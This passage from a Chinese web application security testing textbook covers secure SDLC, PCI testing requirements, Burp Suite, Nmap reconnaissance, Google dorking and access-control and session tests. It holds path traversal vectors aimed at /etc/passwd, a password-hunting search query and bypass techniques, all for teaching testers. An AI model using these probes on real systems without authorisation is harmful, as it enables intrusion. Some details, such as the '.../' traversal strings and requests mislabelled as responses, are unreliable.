##### 11.2.3.1 补丁-修复方法 vs. 安全 SDLC

Web 应用程序安全主要有两种方法——补丁-修复方法和安全 SDLC。

补丁-修复方法——这种方法是指应用程序在经过很少或没有测试的情况下部署到生产环境中。该应用程序充斥着安全漏洞，这些漏洞很可能被利用，之后组织才意识到某组漏洞并为其开发补丁，然后将该补丁部署到 Web 应用程序。几天后，可能会发现 Web 应用程序的另一组漏洞，导致同一循环重复。这是一种战术性的 Web 应用程序安全方法，组织以战术方式对待安全，而未过多关注该循环的长期后果。

安全 SDLC 方法——这种方法主张从 Web 应用程序的创立之初就考虑其安全功能。SDLC 与风险管理流程集成，旨在将安全性纳入应用程序。编码、配置等均基于对应用程序存储、处理和传输的关键信息资产所面临风险的理解。这种方法通过实施最佳安全能力并结合使用安全编码实践来保障 Web 应用程序安全，从而有条不紊地降低（或在某些情况下减少）Web 应用程序关键信息资产的风险。该方法还提供一种面向流程的测试方法论，主张在整个 SDLC 期间开展一组平衡的活动，确保将应用程序漏洞降至最低程度。这种方法具有战略性，对安全有着长期愿景和承诺。

人们可能认为大多数个人和组织会选择安全 SDLC 方法，但大多数组织实际上陷入了补丁-修复方法，从而在部署适当修复之前延长了其漏洞时间窗口。要有效地创建和维护强大的 Web 应用程序，需要采取战略方法。这也是测试 Web 应用程序安全性的关键成功因素之一。





##### 11.2.3.2 测试频率

我们已深入探讨个人和组织可采用的Web应用安全测试方法。该方法主张在整个SDLC期间使用特定的测试程序。这是一种强烈推荐的做法，因为大多数开始将安全性构建到其Web应用中的组织，通常会因缺乏对流程的测试（即监督）而失去对这一目标的跟踪。在SDLC早期开始Web应用测试非常重要。

随着时间的推移，Web应用的底层基础设施需要针对针对某些漏洞编写的攻击进行加固。还存在一种情况，即针对Web应用的攻击会随时间不断演变，Web应用开发组织需要保持警觉并采取主动措施，确保应用能够抵御新时代、复杂攻击的挑战。无论Web应用本身的安全性如何，都会发生这种情况。补丁管理、定期渗透测试和漏洞评估是确保关键任务Web应用保持安全的当务之急。

##### 11.2.3.3 安全文档

组织必须为Web应用安全测试制定明确的程序（或一组明确的程序）。文档是安全测试流程成功的主要促成因素。必须对针对Web应用运行的所有测试结果进行适当记录，并根据严重性或其他指标对调查结果进行排名。还需要有已执行测试程序的证据，以便根据风险评估其适当性。文档还包括修复的重要方面。为修复安全测试程序调查结果而采取的行动也需要记录。当组织在人力方面扩大或缩小规模时，这尤其有用，因为它为承担Web应用安全测试工作的个人提供了全面的参考指南。

##### 11.2.3.4 测试组合

我们已经指出，VA和PT需要通过手动和自动化方法执行。虽然自动化工具部署极其方便——只需点击按钮，即可进行相当大规模的漏洞评估——但也是众所周知的，自动化漏洞评估工具无法覆盖逻辑缺陷和更高级类型的攻击，而这些是熟练的渗透测试人员和漏洞评估人员可以执行的。因此，必须对Web应用进行黑盒安全测试，使用手动程序以及自动化漏洞评估和渗透测试工具的组合。

#### 11.2.4 Web应用安全测试与安全合规

大多数安全合规要求并未明确规定执行Web应用安全测试或任何特定类型的安全测试。例如，《萨班斯-奥克斯利法案》更多关注内部控制以及财务报表编制周围的控制。是否启动涉及漏洞评估和渗透测试的安全测试流程，完全取决于审计师的观点。另一方面，HIPAA以风险评估为基础，并依赖风险评估得出的控制措施，而GLBA和SB-1386则不关注任何特定的安全测试要求。另一方面，PCI标准具有规定性，确实对持卡人环境（存储、处理或传输持卡人信息的环境）的安全测试有具体要求。我们将探讨PCI标准中关于Web应用安全测试和一般安全测试的一些要求。如下：

- PCI在其要求11中规定了某些类型的安全测试：定期测试安全系统和流程。要求11.2规定，组织需要每季度或在网络拓扑发生“重大”变化后执行内部和外部漏洞扫描。内部漏洞扫描可由内部人员执行，但外部漏洞扫描应由批准的扫描供应商（ASV）运行。这些实体是由支付卡行业-安全标准委员会（PCI-SSC）批准的扫描供应商。内部和外部漏洞扫描都需要关注网络层和应用层漏洞，并能够检测Web应用漏洞，例如跨站点脚本。PCI-SSC的扫描规范还要求检测不安全数据库配置等漏洞。

- PCI标准的要求11.3规定，组织需要每年执行一次内部和外部渗透测试。此次渗透测试应关注网络层和应用层。标准规定，这两项渗透测试都必须由具备执行所述测试技能和能力的个人进行。

- 除了要求11之外，PCI标准的要求6（PA-DSS的情况为要求5）要求任何范围内的Web应用都要针对所有OWASP Top 10漏洞进行测试，这些漏洞包括跨站点脚本和SQL注入。除此要求外，PCI标准的要求6.6还要求面向外部的Web应用至少每年接受一次手动或自动化Web应用漏洞评估，或在面向公众的Web应用前部署Web应用防火墙。

### 11.3 总结

在本章中，我们概述了Web应用安全测试方法和一些测试技术。我们还深入探讨了测试Web应用安全性的必要性。作为这项活动的一部分，为Web应用安全测试定义有效且全面的方法非常重要。随后，我们探讨了安全测试与风险管理流程的关系，并详细阐述了威胁建模在发展全面安全测试实践中的重要性。讨论了安全SDLC各阶段可采用的各种技术。最后，强调了强大安全测试程序的一些成功因素。我们还回顾了本章中与Web应用安全测试相关的一些重要安全合规要求。

## 第 12 章

## 实用 Web 应用安全测试

在软件开发生命周期（SDLC）的设计、开发及其他阶段，评估Web应用中可能出现的各种安全漏洞非常重要。在应用部署到实时生产环境之前，必须全面测试其安全缺陷。在本章中，我们将探讨用于评估Web应用安全性的一些实用技术。

### 12.1 Web 应用漏洞评估与渗透测试

#### 12.1.1 实用 Web 应用测试方法

我们已在第11章中对Web应用漏洞评估和渗透测试活动进行了基本介绍。漏洞评估的目标是尽可能多地发现系统中存在的漏洞。漏洞评估（VA）包括针对Web应用及其平台元素（如Web服务器/应用服务器、数据库和操作系统）执行测试，以识别漏洞，并根据其对Web应用适用的严重性对发现的漏洞进行排名。VA活动后通常会跟进渗透测试（PT）。PT在VA的基础上更进一步。一旦识别出漏洞，渗透测试人员就会像现实世界中的Web应用攻击者一样，对Web应用发起攻击。因此，PT提供了组织可能面临的潜在攻击的概念验证，还旨在识别和修复系统中可能存在的其他漏洞（除了已识别的弱点之外）。因此，在Web应用部署到实时生产环境之前，对其执行VA和PT是值得的。





在本章中，我们将讨论一些针对 Web 应用程序的实用黑盒测试技术，涵盖 VA 和 PT。本章不会深入探讨 Web 应用程序的白盒测试流程，因为我们已在本书第 2 节中讨论过相同内容。

#### 12.1.2 实用安全测试的工具和技术

要进行有效的 Web 应用程序漏洞评估和渗透测试，需要使用一些特定的工具和技术。不同的工具需要用于安全测试的不同功能和不同阶段。让我们探讨一些可用于进行 Web 应用程序渗透测试的工具和技术类型。其中一些包括

- 主要工具—Web 应用程序代理
- 通用安全评估工具

##### 12.1.2.1 主要工具—Web 应用程序代理

Web 应用程序代理是一种用于执行 Web 应用程序安全评估的特定工具。该工具本质上是一种 Web 代理，它拦截来自和发往 Web 应用程序的请求和响应，并允许测试人员修改 HTTP 请求和响应信息，以评估 Web 应用程序的安全漏洞。Web 应用程序代理还通过为 XSS、SQL 注入、路径遍历等提供现成的攻击向量，便利了 Web 应用程序安全测试过程。测试人员可以使用特定模块对 Web 应用程序执行漏洞评估和渗透测试。测试人员可以轻松根据需要修改参数信息、添加参数、减少参数，并更改 HTTP 请求和响应标头信息。Web 应用程序代理的其他一些功能包括以下内容：

- 爬行
- SSL 支持
- 请求和响应拦截
- 扫描

**爬行**—Web 应用程序代理会爬取目标 Web 应用程序，以获取有关目录结构和文件的信息。代理还提供有关任何以 HTTP 200（成功请求）响应以及其他 HTTP 响应（如 HTTP 401（未授权访问）、HTTP 500（内部服务器错误）等）响应的页面的信息。图 12.1 说明了 Web 应用程序代理爬行功能的使用。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_279_0.png)

图 12.1 Burp Suite（一种 Web 应用程序代理）的爬行功能。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_279_1.png)

图 12.2 Web 应用程序代理的 SSL 支持。

**SSL 支持**—Web 应用程序代理也可通过 HTTPS 连接工作；为代理提供的内置 SSL 证书可用于通过连接到代理服务器来拦截浏览器与 Web 应用程序之间的连接。图 12.2 是 Web 应用程序代理 Burp Suite Professional 的 SSL 支持屏幕截图。

**请求和响应拦截**—代理具有拦截 HTTP 请求和响应的功能，以便测试人员在请求和响应信息传输到 Web 应用程序之前即时编辑它们。请求参数以表格视图填充，以便测试人员轻松查看和修改参数。在 Web 应用程序代理的情况下，隐藏参数也可见。拦截请求和响应特别有用，因为用户可以绕过用户输入的 JavaScript 验证并拦截正在发送到服务器的信息。代理还具有将字符串转换为不同编码格式（包括 Base64、SHA-1 和 MD5 等）的功能。图 12.3 是突出显示 HTTP 请求和响应拦截的屏幕截图。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_280_0.png)

图 12.3 在 Burp Suite（一种 Web 应用程序代理）中拦截 HTTP 请求。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_280_1.png)

图 12.4 使用 Burp Suite Professional 进行自动 Web 应用程序漏洞扫描。

**扫描**—Burp Suite Professional 和 Paros 等一些 Web 应用程序代理还提供 Web 应用程序漏洞扫描器，以对 Web 应用程序执行自动化测试。自动化漏洞评估方法与手动方法相结合，对于完成全面的 Web 应用程序安全评估是必要的。必须将代理更新到最新版本，因为 Web 应用程序的攻击向量在不断演变。图 12.4 是一张屏幕截图，说明了 Web 应用程序代理 Burp Suite Professional 的自动 Web 应用程序漏洞评估功能。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_281_0.png)

图 12.5 Mozilla Firefox 扩展 TamperData 的屏幕截图。

当今市场上有几种代理工具，有些是免费的，有些是商业的。我们将使用 Burp Suite Professional 来解释 Web 应用程序安全测试的某些概念。Burp Suite Professional 是一款商业应用程序，但它也有一个免费版本，不包含漏洞扫描工具。其他一些代理工具包括 OWASP 的 WebScarab、Paros 以及 Mozilla Firefox 扩展 TamperData（参见图 12.5）等。

##### 12.1.2.2 通用安全评估工具

有多种其他工具可用于执行 Web 应用程序安全评估。其中一些如下：

**网络监控工具**—网络监控工具可用于嗅探客户端和服务器之间的流量。可使用 Wireshark 和 TCPDump 等工具执行此活动。

**网络端口扫描工具**—网络端口扫描工具通过识别开放端口以及运行在其背后的服务，提供大量信息。例如，端口 3306 通常是 MySQL 数据库端口。了解此信息可以让测试人员在渗透 Web 应用程序安全方面占据更大优势。Nmap 和 Nessus 是可用于执行端口扫描的一些工具。

**侦察工具**—有几种工具可提供有关托管 Web 应用程序的服务和操作系统详细信息的信息。其中一些工具会获取有关托管 Web 应用程序的 Web 服务器、所使用的 SSL 证书类型等信息。

* 我们在第 12 章中使用 Burp Suite Professional v 1.3 Beta 演示了一些测试技术。

### 12.2 Web 应用程序的实用安全测试

在本节中，我们将探讨一些测试 Web 应用程序安全性的方法，重点介绍用于安全测试的特定关键方法论。本节特别总结了重要的安全测试方面，而不深入探讨任何特定的测试技术/方法论。Web 应用程序漏洞评估和渗透测试本身是一个详尽的主题，本书不打算如此深入地涵盖该主题。对于更高级的 Web 应用程序渗透测试，我们将读者引向诸如 OWASP 测试指南等全面资源，该资源深入探讨了 Web 应用程序的测试方法论。本节将讨论的 Web 应用程序的一些重要安全测试方面如下：

- 信息收集和枚举
- 测试 Web 应用程序访问控制
- 测试数据验证

#### 12.2.1 信息收集和枚举

信息收集是执行 Web 应用程序漏洞测试（随后是渗透测试）的第一步。为了对 Web 应用程序进行有效且熟练的入侵，测试人员需要尽可能多地获取有关目标应用程序及其环境的信息。我们将探讨一些信息收集和枚举技术，包括以下内容：

- DNS 和 WHOIS 信息枚举
- 操作系统和服务枚举
- 爬行
- 搜索引擎侦察

##### 12.2.1.1 DNS 和 WHOIS 信息枚举

获取目标应用程序信息的首要方法之一是通过主机发现途径。多个数据库中可用的 WHOIS 信息可用于对 Web 应用程序及其托管服务器进行一些基本的被动枚举。WHOIS 本质上是一种用于查询数据库以获取域名或 IP 地址（IP 地址块）注册者信息的协议。WHOIS 查询提供大量信息，例如域名注册者、用户名、电子邮件、地址和电话号码。WHOIS 查询可以从操作系统的命令提示符执行。例如，在 Unix 操作系统中，WHOIS 命令后跟主机域名或 IP 地址，可从命令行提供 WHOIS 信息。WHOIS 信息也可以通过访问 WHOIS 或 DNS 网站获得，这些网站查询 Internet 数据库以提供目标域或 IP 地址的详细信息。这些网站还为攻击者或渗透测试人员提供其他有用详细信息，例如托管提供商、托管 Web 站点/应用程序的服务器类型和版本、域名转移和更新详细信息等。测试人员或攻击者可以根据使用 WHOIS 查询域信息所提供的有用数据来对应用程序进行画像。图 12.6 说明了使用 Web 站点获取目标域详细信息的方法。





![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_283_0.png)

图 12.6 使用 WHOIS 获取目标域详细信息的网站。

##### 12.2.1.2 操作环境和服务枚举

操作环境和服务枚举是测试 Web 应用程序时收集信息的关键步骤之一。OS 和服务枚举的目的是获取托管 Web 应用程序的系统的操作系统及其运行服务的信息。Web 服务器、应用程序服务器和数据库服务可以借助某些技术进行枚举。例如，Web 应用程序可能运行在 Ubuntu 9.1 服务器上，并配有 Apache Tomcat v. 6.0 和 MySQL 数据库。攻击者或测试人员可以深入了解此环境，并执行更具体的测试程序，试图暴露系统中可能存在的某些漏洞。操作环境枚举也可以通过端口扫描来执行。

端口扫描是一项用于发现开放端口（用于服务通信的端口）并了解任何有趣端口的测试，这些端口可能被用来发起攻击并突破系统的安全性。端口扫描借助某些工具执行，测试人员使用这些工具来识别开放且易受攻击的服务。端口扫描清楚地显示，托管 Web 应用程序的服务器可能存在漏洞，因为它支持 SSL v. 2.0，这被认为是不安全的。以下摘录是来自流行端口扫描工具 Nmap 的端口扫描结果。

```
Starting Nmap 5.00 ( http://nmap.org ) at 2009-12-04 23:21 IST
Stats: 00:12 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
Interesting ports on w5.interactivedns.com (192.168.1.1):
Not shown: 979 closed ports
PORT STATE SERVICE VERSION
21/tcp open ftp Microsoft ftpd
25/tcp open smtp MailEnable smtpd 1.981--
|_ smtp-commands: EHLO home [192.168.1.1], this server offers 4 extensions, AUTH LOGIN, SIZE 20480000, HELP, AUTH=LOGIN
26/tcp open smtp MailEnable smtpd 1.981--
|_ smtp-commands: EHLO home [192.168.1.1], this server offers 4 extensions, AUTH LOGIN, SIZE 20480000, HELP, AUTH=LOGIN
53/tcp open domain ISC BIND 9.2.4
80/tcp open http Microsoft IIS webserver 6.0
|_html-title: Example Dot.com | Home
110/tcp open pop3 MailEnable POP3 Server
| pop3-capabilities: USER TOP UIDL
135/tcp filtered msrpc
139/tcp filtered netbios-ssn
443/tcp open ssl/http Microsoft IIS webserver 6.0
|_sslv2: server still supports SSLv2
445/tcp filtered microsoft-ds
1022/tcp filtered unknown
1023/tcp filtered netvenuechat
1025/tcp open msrpc Microsoft Windows RPC
3306/tcp open mysql?
3389/tcp open microsoft-rdp Microsoft Terminal Service
3914/tcp open msrc Microsoft Windows RPC
8009/tcp open ajp13
8080/tcp open http Apache Tomcat/Coyote JSP engine 1.1
|_html-title: Apache Tomcat/5.5.4
8009/tcp open http Microsoft IIS webserver 6.0
|_html-title: The page must be viewed over a secure channel
8402/tcp open http Microsoft IIS webserver 6.0
|_html-title: Plesk Site Builder
8443/tcp open http Apache httpd 2.0.52 (mod_ssl/2.0.46 OpenSSL/0.9.7b PHP/4.3.4)
|_html-title: 400 Bad Request
Device type: general purpose
Running: Microsoft Windows 2003 SP1 or SP2
OS details: Microsoft Windows Server 2003 SP1 or SP2
Service Info: Host: win1.interactivedns.com; OS: Windows
```

WHOIS 互联网网站也提供关于 Web 应用程序托管服务器类型的基本信息。例如，网站 whois.domaintools.com 提供关于服务器 IP 地址以及 Web 应用程序托管的 Web 服务器类型的详细信息。图 12.7 说明了使用互联网网站获取目标主机服务器和操作系统详细信息的方法。

SSL 信息也是 Web 应用程序安全测试的重要信息收集工具。测试人员应收集有关 SSL 证书的信息，以确保其足够强。测试人员应部署类似 HTTPPrint 的软件来枚举正在部署以保护组织 Web 应用程序的 SSL 证书的强度。

##### 12.2.1.3 网络爬虫

Web 爬虫是 Web 上一种有用的信息收集工具。Web 应用程序通常由多个页面组成，这些页面位于服务器公共文件夹的多个目录中。这些页面是 Web 应用程序的一部分，可用于执行应用程序的多项活动。Web 爬虫工具提供 Web 应用程序的目录结构。它会递归定位 Web 应用程序的文件夹和文件，并将输出显示给用户。一些 Web 爬虫工具还提供对测试人员非常有用的其他信息。其中一些信息是，爬虫工具会查询 Web 页面，并返回有关该页面是否受访问控制或可以无需任何访问控制要求即可访问的信息。测试人员从 Web 应用程序爬虫过程中获得宝贵信息。测试人员了解 Web 应用程序的目录结构，并据此可以针对每个页面或针对整个 Web 应用程序执行特定的安全测试。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_285_0.png)

图 12.7 从互联网 WHOIS 服务枚举的服务器和 OS 信息。

##### 12.2.1.4 搜索引擎侦察

搜索引擎侦察是 Web 应用程序安全测试中一种相对较新的信息收集方法。搜索引擎网站上的精心设计的搜索查询可提供有关目标 Web 应用程序/网站的关键信息。搜索引擎查询会揭示有关目标 Web 应用程序/网站的几种敏感信息。精心设计的搜索引擎查询已揭示 Web 应用程序中的多个敏感目录，例如密码、日志和应用程序错误消息。例如，不安全的网站可能包含未受保护的密码文件，通过向搜索引擎构建搜索查询，测试人员和攻击者可能能够访问密码文件或包含密码的受限服务器文件夹。Google 搜索引擎上的搜索查询 "allinurl: cgi-bin password" 可提供访问密码文件和进程的权限，这些文件和进程会揭示有关 Web 应用程序和网站的敏感信息，例如密码。图 12.8 是查找密码的 Google 查询的屏幕截图。

像 Google 这样的多个搜索引擎还会缓存网站和 Web 应用程序的网页，这可能会揭示网站/Web 应用程序在以前日期可能存在的潜在安全漏洞。例如，如果包含恶意代码的网站在被发现后从互联网上下线，搜索引擎结果中的缓存页面仍然会保留较早的（已感染）页面，这使黑客能够使用各种其他托管提供商创建多个恶意网页。测试人员还必须检查包含此类漏洞的缓存页面，并将其提请组织注意。

搜索引擎也可用于 Web 爬虫。例如，使用 Google 搜索查询 "site:" 后跟要测试的域名，可以枚举 Web 应用程序中存在的所有索引页面和目录。因此，测试人员不仅可以依赖工具来执行 Web 爬虫，还可以使用搜索引擎来执行爬虫活动。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_286_0.png)

图 12.8 使用精心设计的 Google 搜索查询通过“Google Hacking”查找密码文件。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_286_1.png)

图 12.9 用于揭示目标域所有页面的 Google 搜索查询。

图 12.9 说明了 Google 搜索查询如何为目标域生成所有索引页面。

搜索引擎查询会产生几种其他类型的有趣信息。互联网论坛消息是一些最容易被忽视但却非常能揭示敏感组织信息的来源。组织中的用户经常在互联网论坛上发布关于工作中面临的某些问题或难题的消息。例如，应用程序开发人员可能会在互联网论坛上发布一些关于尝试执行数据库加密时遇到的问题的提问。这些个人中的一些人会在发布这些消息时附上他们的姓名、所在组织的名称、他们正在从事的软件项目类型，有时甚至包括


他们在遇到问题时提供完整的代码片段，而不筛选关于组织或应用程序代码中包含的任何敏感信息。这些信息有助于测试人员（和攻击者）深入了解目标应用程序。掌握这些知识后，测试人员可能能够针对Web应用程序进行更熟练的测试。

#### 12.2.2 测试 Web 应用程序的访问控制

##### 12.2.2.1 测试不安全密码

密码是当今世界Web应用程序最依赖的身份验证机制。然而，由于应用程序设计不安全、缺乏安全意识和疏忽，密码通常以不安全的方式实现，导致应用程序和敏感信息被攻破。用户名/密码的不安全实现或许是应用程序被攻破的主要原因。经常发现Web应用程序用户使用不安全的密码来对系统进行身份验证。'123456'或'admin'等不安全密码在Web应用程序、服务器、数据库和网络组件中被大量使用。测试人员必须首先测试Web应用程序是否使用容易猜测的密码，并尝试访问该应用程序。容易猜测的弱密码将表明Web应用程序没有对其用户强制实施强密码要求，因此纠正上述异常非常重要。电子商务和银行等应用程序必须确保强密码要求，以及密码过期、密码锁定和重置等其他要求。

##### 12.2.2.2 测试凭据通过加密通道传输

网络监控，也称为网络嗅探，是另一种攻击者以最小努力获得丰富结果的攻击。个人可以嗅探通过网络传输的网络流量并窃取凭据。测试人员需要检查凭据等敏感信息是否通过加密连接传输。测试人员可以使用Wireshark、Ethereal或TCPDump等工具嗅探网络数据包，并重新生成服务器和客户端之间的HTTP消息，以获取用户名、密码、信用卡号码等敏感信息。对Web应用程序的加密传输借助安全套接层/传输层安全（SSL/TLS）实现。HTTP流量与SSL/TLS结合后会产生超文本传输协议安全版（HTTPS）。当流量通过HTTPS协议发送时，客户端和服务器之间的连接是加密的，不易受到网络流量监控或嗅探的影响。但是，非常重要的一点是，仅实现SSL/TLS并不能解决这个问题。用于创建加密传输的证书应具备一定水准，以确保加密流量不能被攻击者暴力破解或以其他方式读取。我们在第8章中已经反对使用不安全的加密算法和哈希函数，如MD5和RC4。测试人员还必须验证证书的强度是否达标。这可以借助SSLDump或HTTPSprint等SSL/TLS枚举工具来完成，这些工具会提供SSL/TLS证书强度的详细信息。测试人员还可以从浏览器中检查SSL证书，以查看支持的加密算法类型，然后根据此检查评估证书及其提供的加密强度。图12.10显示了从浏览器访问的SSL/TLS证书的强度。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_288_0.png)

图12.10 从浏览器查看的SSL/TLS证书屏幕截图。

Web应用程序漏洞评估工具会自动评估用于创建与Web应用程序加密连接的SSL/TLS证书的强度，如果这些证书质量较差，则会在评估报告中将其突出显示为潜在安全漏洞。SSL漏洞也会由Nmap等端口扫描或网络漏洞评估工具突出显示。以下是Nmap端口扫描结果的摘录，包含关于支持不安全SSL v. 2.0的服务器的详细信息。

```
443/tcp open ssl/http Microsoft IIS webserver 6.0
|_html-title: 403 Forbidden
|_sslv2: server still supports SSLv2
```

在多种情况下，强SSL/TLS的实现也可能存在缺陷。攻击者可能能够强制用户通过HTTP连接向Web应用程序提交敏感信息；也就是说，Web应用程序不要求仅通过HTTPS提交敏感信息。Web应用程序应配置为仅允许通过带POST请求的HTTPS传输凭据和信用卡信息等敏感信息；如果Web应用程序未能做到这一点，测试人员必须将漏洞通知组织。

##### 12.2.2.3 测试身份验证架构

实施身份验证系统是Web应用程序安全的重要要求。身份验证被视为Web应用程序的边界安全措施，如果被攻破，可能导致应用程序及其存储、处理或传输的敏感信息被攻破。目前使用的身份验证错误实施方式有多种，我们将介绍其中几种重要的：

- **直接页面请求。** 第一个是直接页面请求。例如，攻击者访问一个Web应用程序，该应用程序向他/她显示一个登录页面，要求提供凭据。攻击者尝试直接访问受限页面，如果身份验证系统实现不当且未将身份验证和授权要求绑定到页面，则攻击者被允许访问请求的页面以及应用程序的所谓敏感和受限资源。

- **参数修改。** 多种身份验证系统中常见的另一个缺陷是参数修改，也称为参数篡改。在某些身份验证机制中，某些参数会随用户凭据一起传递以对Web应用程序进行身份验证。例如，某些Web应用程序会传递类似“authenticated”或“validated”的参数，该参数可以通过Web应用程序代理设置为“yes”，或直接在URL中设置参数。这会导致身份验证发生，无论传递的凭据是否无效。图12.11突出显示了使用Web应用程序代理通过篡改参数来绕过其身份验证系统的HTTP请求篡改。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_289_0.png)

图12.11 篡改参数以绕过Web应用程序身份验证系统。

##### 12.2.2.4 测试注销和其他功能

理想情况下，用户退出应用程序后，其会话应被失效或销毁。用户退出应用程序后，不应能够重用该会话。测试人员首先应检查Web应用程序的每个页面是否都有注销功能，从而使用户随时可以退出应用程序。测试人员还应测试有效的注销机制，即用户在未重新进行身份验证的情况下无法访问应用程序。可以进行的基本测试之一是在用户退出后使用后退按钮。如果后退按钮使测试人员能够访问Web应用程序的受限部分，则说明会话管理功能和注销功能实现不当。另一种测试是在测试人员经过身份验证时记下或复制会话标识符。测试人员应尝试通过将会话标识符设置为之前身份验证时存在的值来访问Web应用程序的受限部分。如果应用程序没有针对非活动或已失效会话的跟踪系统，则用户将使用相同的会话ID登录到应用程序，这证明注销和会话管理功能实现不当。

测试人员还应检查浏览器缓存中信息的缓存情况。Web应用程序在退出后不会自动清除缓存。理想情况下，Web应用程序不应实现为在用户浏览器中缓存任何敏感信息。这可以通过查看HTTP响应头来测试。以下给出的HTTP响应显示了缓存页面和非缓存页面之间的区别。

```
GET / HTTP/1.1
Host: www.example.co.in
User-Agent: Mozilla/5.0 (Macintosh; U; Intel Mac OS X 10.5; en-US;
rv:1.9.1.6) Gecko/20091201 Firefox/3.5.6
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-us,en;q=0.7,kn;q=0.3
Accept-Encoding: gzip,deflate
Accept-Charset: ISO-8859-1,utf-8;q=0.7,*;q=0.7
Keep-Alive: 300
Proxy-Connection: keep-alive
```

上述示例显示了将Web应用程序信息缓存在用户浏览器中的HTTP响应头。

```
GET /accounts/OfflineManifest HTTP/1.1
Host: www.example.com
User-Agent: Mozilla/5.0 (Macintosh; U; Intel Mac OS X 10.5; en-US;
rv:1.9.1.6) Gecko/20091201 Firefox/3.5.6
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-us,en;q=0.7,kn;q=0.3
Accept-Encoding: gzip,deflate
Accept-Charset: ISO-8859-1,utf-8;q=0.7,*;q=0.7
Keep-Alive: 300
Connection: keep-alive
Cache-Control: no-cache, no-cache
Pragma: no-cache, no-cache
Cookie: Locale_session=en; BALX=jiFjFdR0PDq; PREF=ID=9edca9467bac7d0d:TM=1262660023;Lm=1262660023;S=Sb_FOSYmVqeoMoC7O; NID=30=6OAx-
4uBuu8X8SezaaSU\X9yFFq-X4NpJsbGEkKehlVVKFFiFho7RtyVdvsvAOP_
re9LC7EmRnGzVSCRvWYM6S5zXnVmYaIlZTBkQmPpEsocjGj3abY6k4Pk9c6LEgF0;
TZ=-330
```





上述示例显示了一个 HTTP 响应头，其中 Pragma 设置为 "no-cache"，这意味着页面不会在浏览器中缓存。因此，任何敏感信息都不会被缓存并存储在用户的浏览器中。

##### 12.2.2.5 测试弱会话标识符或不安全会话标识符

Web 应用程序广泛使用会话标识符来跟踪状态。用户在原本静态的 Web 应用程序中的活动之所以能够保持活跃，仅仅是因为会话和会话跟踪。然而，会话管理实现不当使它们易受攻击，从而对 Web 应用程序产生致命后果。针对会话的最简单且最具破坏性的攻击之一是操纵 Web 应用程序中的非安全会话标识符。某些 Web 应用程序会生成容易被猜测或非随机的会话标识符给用户。攻击者可以识别 Web 服务器向用户发出的会话标识符的模式，并基于该模式，攻击者可以递增或递减会话标识符的值，从而获得对用户会话的访问权限。例如，Web 应用程序发出的会话 ID 为 1001，然后在 Web 应用程序中的每个用户会话中递增。攻击者或测试人员可以猜测一个随机会话标识符，例如 1023，并获得对用户会话的访问权限。在获得对用户会话的访问权限后，攻击者可以访问敏感信息并攻破 Web 应用程序。测试非安全会话标识符可以通过使用 Web 应用程序代理篡改会话参数值，或直接在 URL 中输入来完成。浏览器也可用于篡改会话值。某些浏览器扩展（如 Firefox 的 Add & Edit Cookies）允许用户编辑保存在浏览器中的 cookie 值。BurpSuite 还有一个名为 Burp Sequencer 的功能，它从应用程序中提取几百个会话 ID 并对其进行随机性测试。将执行多项计算，以得出会话 ID 的随机性和强度指标。

##### 12.2.2.6 测试会话固定

当 Web 应用程序未使已通过身份验证的用户的会话失效，并使用已存在的会话 ID 来跟踪 Web 应用程序中的用户会话时，就会发生会话固定。攻击者或测试人员应模拟会话固定攻击，以测试 Web 应用程序的会话管理是否不当。测试人员应登录上述 Web 应用程序，该应用程序会向其颁发一个会话标识符。用户应尝试使用相同的会话 ID 对 Web 应用程序进行身份验证，如果应用程序在未使会话失效并颁发新会话的情况下登录用户，则该应用程序易受会话固定攻击。

##### 12.2.2.7 测试路径遍历

路径遍历是一种攻击，攻击者试图访问托管 Web 应用程序的服务器上某些不应由公共领域个人查看的敏感文件。理想情况下，Web 服务器和 Web 应用程序配置为允许用户访问 Web 文档根目录中的文件。然而，由于 Web 应用程序访问控制实现不当，攻击者能够浏览 Web 文档根目录之外的其他文件和文件夹，例如 /etc/passwd 文件，该文件包含访问服务器/Web 应用程序的密码。要测试路径遍历，测试人员必须尝试某些攻击向量以访问服务器/应用程序上的敏感文件。它们如下：

- http://www.vulnerable-app.com/index.jsp?item=.../.../.../.../.../etc/passwd
- http://www.vulnerable-app.com/index.jsp?item=.../.../.../.../.../boot.ini

##### 12.2.2.8 测试客户端授权漏洞

Web 应用程序的基于角色的访问控制（RBAC）理想情况下是通过授权应用程序用户访问应用程序的某些部分来实现的。低权限用户可以访问某些页面并执行某些操作，而高权限用户可以访问同一 Web 应用程序中的其他某些页面和特权操作。如果授权不是由服务器驱动的，即服务器强制执行 Web 应用程序中主体（用户）到对象（页面和操作）的授权规则，那么攻击者可以通过权限提升轻松攻破应用程序。当今许多 Web 应用程序过度依赖 JavaScript，授权控制也不例外。Web 应用程序依赖 JavaScript 来为用户提供对应用程序页面和操作的访问权限。用于授权用户访问 Web 页面的 JavaScript 代码如下：

```
function Menu()
{
 var UserRole=document.getElementById('userRole').value;
 switch(UserRole)
 {
 case '*elevatedPrivUser':
 document.getElementById('thisScreen').style.display='none';
 break;
 case '*lowerPrivUser':
 document.getElementById('someOtherScreen').style.display='none';
 break;
 case '*evenLowerPrivUser':
 document.getElementById('yetAnotherScreen').style.display='none';
 break;
 }
 }
```

从上面的代码片段可以看出，菜单是根据 JavaScript 为每个用户生成的，用户可见的页面数量取决于用户权限。在上述情况下，测试人员要做的一切就是在其浏览器中禁用 JavaScript，以便以 Web 应用程序高权限用户的身份访问所有页面并执行所有操作。

或者，测试人员还可以使用 Mozilla Firefox 的 NoScript 等浏览器插件，该插件可禁用特定页面的 JavaScript 并执行高权限用户可能执行的操作。有关类似攻击的更多信息可在 Abhay Bhargav 的博客上找到。

- 该攻击可在 http://citadelnotes.blogspot.com/2009/05/overreliance-on-javascript-pen-testers.html 上找到。

